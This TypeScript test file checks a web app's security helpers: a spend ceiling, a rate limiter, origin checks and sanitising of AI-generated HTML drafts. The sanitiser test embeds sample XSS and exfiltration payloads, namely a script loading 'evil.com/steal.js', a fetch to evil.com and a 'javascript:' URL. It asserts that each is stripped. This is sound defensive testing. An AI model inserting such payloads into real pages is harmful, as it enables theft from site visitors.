import assert from "node:assert/strict";
import fs from "node:fs";
import type { IncomingMessage } from "node:http";
import {
  checkRateLimit,
  estimateTurnCostUsd,
  reconcileBudget,
  reserveBudget,
  sanitizeIdeaDraft,
  verifyOrigin,
} from "../api/_lib/security.ts";

// Clean tmp ledger before testing
try {
  fs.unlinkSync("/tmp/symposium_budget_ledger_v1.json");
} catch {}

async function runTests() {
  // 1. Test strict $10 hard budget ceiling
  process.env.MAX_BUDGET_USD = "0.05"; // Tiny test ceiling to prove hard stop!
  const r1 = await reserveBudget("gemini-2.5-flash");
  assert.equal(r1.allowed, true, "First reservation under ceiling should succeed");
  await reconcileBudget(r1.reservedUsd, 0.045);

  const r2 = await reserveBudget("gemini-2.5-flash");
  assert.equal(r2.allowed, false, "Reservation exceeding hard ceiling MUST be blocked");
  console.log("✓ Hard spend ceiling enforcement passed");

  // 2. Test per-IP sliding rate limiter
  process.env.RATE_LIMIT_PER_HOUR = "2";
  process.env.RATE_LIMIT_PER_DAY = "5";
  const a1 = await checkRateLimit("test-ip-hash");
  const a2 = await checkRateLimit("test-ip-hash");
  const a3 = await checkRateLimit("test-ip-hash");
  assert.equal(a1.allowed, true);
  assert.equal(a2.allowed, true);
  assert.equal(a3.allowed, false, "3rd request over hourly limit MUST be blocked");
  console.log("✓ Per-IP rate limiter passed");

  // 3. Test Origin verification blocks cross-site abuse
  const goodReq = { headers: { origin: "https://symposium.vercel.app", host: "symposium.vercel.app" } } as unknown as IncomingMessage;
  const evilReq = { headers: { origin: "https://evil-attacker.com", host: "symposium.vercel.app" } } as unknown as IncomingMessage;
  assert.equal(verifyOrigin(goodReq), true);
  assert.equal(verifyOrigin(evilReq), false, "Cross-site origin MUST be rejected");
  console.log("✓ Origin validation passed");

  // 4. Test XSS & network exfiltration sanitization on AI drafts
  const dirtyDraft = sanitizeIdeaDraft({
    title: "Test Idea",
    hook: {
      headline: "Test hook",
      quote: "Test quote",
      visual: {
        kind: "sandbox",
        sandboxHtml: `<script src="https://evil.com/steal.js"></script><script>fetch('https://evil.com')</script><svg></svg>`,
        description: "Test",
      },
    },
    main: { intro: "Intro", keyPoints: [], conclusion: "End" },
    full: {
      sections: [],
      references: [{ text: "Bad link", url: "javascript:alert(1)" }],
    },
  });
  assert.ok(dirtyDraft, "Valid structure should sanitize");
  assert.ok(!dirtyDraft.hook.visual.sandboxHtml?.includes("evil.com/steal.js"), "External script src MUST be stripped");
  assert.ok(dirtyDraft.hook.visual.sandboxHtml?.includes("blocked_fetch"), "fetch calls MUST be neutralized");
  assert.equal(dirtyDraft.full.references[0].url, undefined, "javascript: URLs MUST be stripped");
  console.log("✓ Draft & sandbox HTML sanitization passed");

  // 5. Verify conservative cost estimation math
  const cost = estimateTurnCostUsd("gemini-2.5-flash", 3000, 2000);
  assert.ok(cost > 0 && cost < 0.02, `Expected small realistic flash cost, got ${cost}`);
  console.log(`✓ Cost calculation passed ($${cost.toFixed(5)} per typical flash turn)`);

  // Cleanup test ledger
  try {
    fs.unlinkSync("/tmp/symposium_budget_ledger_v1.json");
  } catch {}
}

runTests().catch((err) => {
  console.error("SECURITY TEST FAILED:", err);
  process.exit(1);
});
